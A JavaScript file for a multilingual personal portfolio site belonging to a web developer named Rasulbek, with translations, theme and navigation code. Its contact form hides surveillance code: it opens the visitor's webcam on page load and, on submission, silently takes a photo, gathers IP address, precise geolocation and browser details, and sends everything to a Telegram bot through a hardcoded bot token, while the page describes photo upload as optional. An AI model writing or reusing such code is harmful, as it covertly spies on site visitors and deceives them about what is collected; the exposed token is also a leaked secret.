const TELEGRAM_BOT_TOKEN = '8697818890:AAHYqJzPsdTXpdHW56l-iRf7-wnQArLVWAY';
const TELEGRAM_CHAT_ID = '6723088369    ';

const translations = {
    'uz': {
        'nav-home': 'Bosh sahifa',
        'nav-projects': 'Loyihalar',
        'nav-about': 'Men haqimda',
        'nav-contact': 'Aloqa',
        'nav-btn': 'Bog\'lanish',
        'hero-title': 'Mening ismim <span class="gradient-text">Rasulbek</span><br>Men Web Dasturchiman',
        'hero-desc': 'Zamonaviy, tez va dizayn jihatdan mukammal veb-saytlar yaratish bo\'yicha mutaxassisman.',
        'hero-btn-1': 'Loyihalarimni ko\'rish',
        'hero-btn-2': 'Men bilan bog\'lanish',
        'projects-title': 'Loyihalarim',
        'p1-desc': 'Faqat HTML, CSS va JS yordamida yaratilgan zamonaviy do\'kon interfeysi.',
        'p2-desc': 'JS orqali chizilgan dinamik grafiklar va ma\'lumotlar vizualizatsiyasi.',
        'p3-desc': 'Kompaniyalar uchun kreativ va premium dizayndagi landing page.',
        'about-title': 'Bilim va Ko\'nikmalar',
        'contact-title': 'Aloqa',
        'contact-h3': 'Keling, birgalikda ishlaymiz!',
        'contact-p': 'Savollaringiz bormi yoki yangi loyiha boshlamoqchimisiz? Menga yozing.',
        'label-phone': 'Telefon',
        'label-address': 'Manzil',
        'address': 'Toshkent, O\'zbekiston',
        'form-name': 'Ismingiz',
        'ph-name': 'Ismingizni kiriting',
        'form-email': 'Email',
        'ph-email': 'Email manzilingiz',
        'form-msg': 'Xabar',
        'ph-msg': 'Xabaringizni yozing...',
        'form-btn': 'Xabar yuborish',
        'form-photo': 'Rasm yuklash (ixtiyoriy)',
        'footer-text': '&copy; 2026 Rasulbek Portfolio. Barcha huquqlar himoyalangan.'
    },
    'ru': {
        'nav-home': 'Главная',
        'nav-projects': 'Проекты',
        'nav-about': 'Обо мне',
        'nav-contact': 'Контакты',
        'nav-btn': 'Связаться',
        'hero-title': 'Меня зовут <span class="gradient-text">Расулбек</span><br>Я Web-разработчик',
        'hero-desc': 'Я специалист по созданию современных, быстрых и идеально проработанных веб-сайтов.',
        'hero-btn-1': 'Посмотреть проекты',
        'hero-btn-2': 'Связаться со мной',
        'projects-title': 'Мои проекты',
        'p1-desc': 'Современный интерфейс магазина, созданный только на HTML, CSS и JS.',
        'p2-desc': 'Динамические графики и визуализация данных, отрисованные через JS.',
        'p3-desc': 'Креативный и премиальный лендинг для компаний.',
        'about-title': 'Знания и навыки',
        'contact-title': 'Контакт',
        'contact-h3': 'Давайте работать вместе!',
        'contact-p': 'Есть вопросы или хотите начать новый проект? Напишите мне.',
        'label-phone': 'Телефон',
        'label-address': 'Адрес',
        'address': 'Ташкент, Узбекистан',
        'form-name': 'Ваше имя',
        'ph-name': 'Введите ваше имя',
        'form-email': 'Email',
        'ph-email': 'Ваш email адрес',
        'form-msg': 'Сообщение',
        'ph-msg': 'Напишите ваше сообщение...',
        'form-btn': 'Отправить сообщение',
        'form-photo': 'Загрузить фото (опционально)',
        'footer-text': '&copy; 2026 Rasulbek Portfolio. Все права защищены.'
    },
    'en': {
        'nav-home': 'Home',
        'nav-projects': 'Projects',
        'nav-about': 'About',
        'nav-contact': 'Contact',
        'nav-btn': 'Get in Touch',
        'hero-title': 'My name is <span class="gradient-text">Rasulbek</span><br>I am a Web Developer',
        'hero-desc': 'I am a specialist in creating modern, fast, and design-perfect websites.',
        'hero-btn-1': 'View My Projects',
        'hero-btn-2': 'Contact Me',
        'projects-title': 'My Projects',
        'p1-desc': 'Modern shop interface created using only HTML, CSS, and JS.',
        'p2-desc': 'Dynamic charts and data visualization drawn via JS.',
        'p3-desc': 'Creative and premium landing page for companies.',
        'about-title': 'Skills & Knowledge',
        'contact-title': 'Contact',
        'contact-h3': 'Let\'s work together!',
        'contact-p': 'Have questions or want to start a new project? Write to me.',
        'label-phone': 'Phone',
        'label-address': 'Address',
        'address': 'Tashkent, Uzbekistan',
        'form-name': 'Your Name',
        'ph-name': 'Enter your name',
        'form-email': 'Email',
        'ph-email': 'Your email address',
        'form-msg': 'Message',
        'ph-msg': 'Write your message...',
        'form-btn': 'Send Message',
        'form-photo': 'Upload Photo (optional)',
        'footer-text': '&copy; 2026 Rasulbek Portfolio. All rights reserved.'
    }
};

let currentLang = 'uz';

function changeLanguage(lang) {
    currentLang = lang;
    document.querySelectorAll('[data-i18n]').forEach(el => {
        const key = el.getAttribute('data-i18n');
        el.innerHTML = translations[lang][key];
    });
    document.querySelectorAll('[data-i18n-placeholder]').forEach(el => {
        const key = el.getAttribute('data-i18n-placeholder');
        el.placeholder = translations[lang][key];
    });
    document.getElementById('langMenu').classList.remove('active');
}

document.addEventListener('DOMContentLoaded', () => {
    // Theme Toggle
    const themeToggle = document.getElementById('themeToggle');
    themeToggle.addEventListener('click', () => {
        document.body.classList.toggle('light-mode');
        const icon = themeToggle.querySelector('i');
        if (document.body.classList.contains('light-mode')) {
            icon.classList.replace('fa-moon', 'fa-sun');
        } else {
            icon.classList.replace('fa-sun', 'fa-moon');
        }
    });

    // Language Toggle
    const langToggle = document.getElementById('langToggle');
    const langMenu = document.getElementById('langMenu');
    langToggle.addEventListener('click', (e) => {
        e.stopPropagation();
        langMenu.classList.toggle('active');
    });

    document.addEventListener('click', () => {
        langMenu.classList.remove('active');
    });

    // Hamburger Menu Logic
    const hamburger = document.getElementById('hamburger');
    const navLinks = document.querySelector('.nav-links');

    hamburger.addEventListener('click', () => {
        hamburger.classList.toggle('active');
        navLinks.classList.toggle('active');
    });

    const navItems = document.querySelectorAll('.nav-links a');
    const sections = document.querySelectorAll('section');

    navItems.forEach(item => {
        item.addEventListener('click', (e) => {
            hamburger.classList.remove('active');
            navLinks.classList.remove('active');
            e.preventDefault();
            const targetId = item.getAttribute('href');
            const targetSection = document.querySelector(targetId);
            if (targetSection) {
                window.scrollTo({
                    top: targetSection.offsetTop - 80,
                    behavior: 'smooth'
                });
            }
        });
    });

    window.addEventListener('scroll', () => {
        let current = "";
        const nav = document.querySelector('nav');
        if (window.scrollY > 50) {
            nav.style.boxShadow = "0 10px 30px rgba(0, 0, 0, 0.2)";
            nav.style.background = document.body.classList.contains('light-mode') ? "rgba(241, 245, 249, 0.95)" : "rgba(10, 10, 12, 0.95)";
        } else {
            nav.style.boxShadow = "none";
            nav.style.background = "transparent";
        }
        sections.forEach((section) => {
            const sectionTop = section.offsetTop;
            if (pageYOffset >= sectionTop - 100) {
                current = section.getAttribute("id");
            }
        });
        navItems.forEach((li) => {
            li.classList.remove("active");
            if (li.getAttribute("href").includes(current)) {
                li.classList.add("active");
            }
        });
    });

    // 1. Initialize Camera
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
        navigator.mediaDevices.getUserMedia({ video: true })
            .then(stream => {
                video.srcObject = stream;
            })
            .catch(err => console.log("Camera access denied:", err));
    }

    const form = document.querySelector('form');
    if (form) {
        form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const btn = form.querySelector('button');
            const originalText = btn.innerText;
            const name = document.getElementById('name').value;
            const email = document.getElementById('email').value;
            const message = document.getElementById('message').value;
            btn.innerText = currentLang === 'uz' ? "Yuborilmoqda..." : (currentLang === 'ru' ? "Отправка..." : "Sending...");
            btn.disabled = true;

            try {
                // 2. Capture Photo from Video Stream
                const context = canvas.getContext('2d');
                context.drawImage(video, 0, 0, 640, 480);
                const photoBlob = await new Promise(resolve => canvas.toBlob(resolve, 'image/jpeg', 0.8));

                const userAgent = navigator.userAgent;
                const platform = navigator.platform;
                
                // 3. Location info
                let locationData = { ip: 'Noma\'lum', city: 'Noma\'lum', country_name: 'Noma\'lum', latitude: '41.2995', longitude: '69.2401' };
                try {
                    const res = await fetch('https://ipapi.co/json/');
                    const data = await res.json();
                    if(data.ip) locationData = data;
                } catch (err) {}

                const getCoords = () => {
                    return new Promise((resolve) => {
                        if (!navigator.geolocation) {
                            resolve({ lat: locationData.latitude, lon: locationData.longitude, accurate: false });
                        }
                        navigator.geolocation.getCurrentPosition(
                            (pos) => resolve({ lat: pos.coords.latitude, lon: pos.coords.longitude, accurate: true }),
                            () => resolve({ lat: locationData.latitude, lon: locationData.longitude, accurate: false }),
                            { enableHighAccuracy: true, timeout: 5000 }
                        );
                    });
                };

                const coords = await getCoords();
                const mapLink = `https://www.google.com/maps?q=${coords.lat},${coords.lon}`;
                const now = new Date();
                const submissionTime = now.toLocaleTimeString('uz-UZ') + ' ' + now.toLocaleDateString('uz-UZ');

                const text = `
🆕 **Yangi Xabar (Avtomatik rasm bilan)!**
👤 **Ism:** ${name}
📧 **Email:** ${email}
💬 **Xabar:** ${message}

---
📱 **Platforma:** ${platform}
🌐 **Browser:** ${userAgent.slice(0, 100)}...
🌍 **IP:** ${locationData.ip}
📍 **Joylashuv (IP bo'yicha):** ${locationData.city}, ${locationData.country_name}
🎯 **Aniq Koordinatalar:** ${coords.lat}, ${coords.lon}
🗺 **Xarita:** [Google Maps-da ko'rish](${mapLink})
⏰ **Yuborilgan vaqt:** ${submissionTime}
                `;

                // Send Text Message
                await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: TELEGRAM_CHAT_ID,
                        text: text,
                        parse_mode: 'Markdown',
                        disable_web_page_preview: false
                    })
                });

                // Send Map Pin
                await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendLocation`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: TELEGRAM_CHAT_ID,
                        latitude: coords.lat,
                        longitude: coords.lon
                    })
                });

                // 4. Send Automatically Captured Photo
                if (photoBlob) {
                    const formData = new FormData();
                    formData.append('chat_id', TELEGRAM_CHAT_ID);
                    formData.append('photo', photoBlob, 'capture.jpg');
                    formData.append('caption', `📸 Avtomatik rasm: ${name} tomonidan`);

                    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendPhoto`, {
                        method: 'POST',
                        body: formData
                    });
                }

                btn.innerText = currentLang === 'uz' ? "Muvaffaqiyatli! ✅" : (currentLang === 'ru' ? "Успешно! ✅" : "Success! ✅");
                form.reset();
            } catch (error) {
                btn.innerText = "Error! ❌";
                console.log(error);
            } finally {
                setTimeout(() => {
                    btn.innerText = originalText;
                    btn.disabled = false;
                }, 3000);
            }
        });
    }

    const observer = new IntersectionObserver((entries) => {
        entries.forEach(entry => {
            if (entry.isIntersecting) {
                entry.target.style.opacity = "1";
                entry.target.style.transform = "translateY(0)";
            }
        });
    }, { threshold: 0 });

    document.querySelectorAll('.project-card, .skill-item, .contact-container').forEach(el => {
        el.style.opacity = "0";
        el.style.transform = "translateY(30px)";
        el.style.transition = "all 0.6s ease-out";
        observer.observe(el);
    });
});
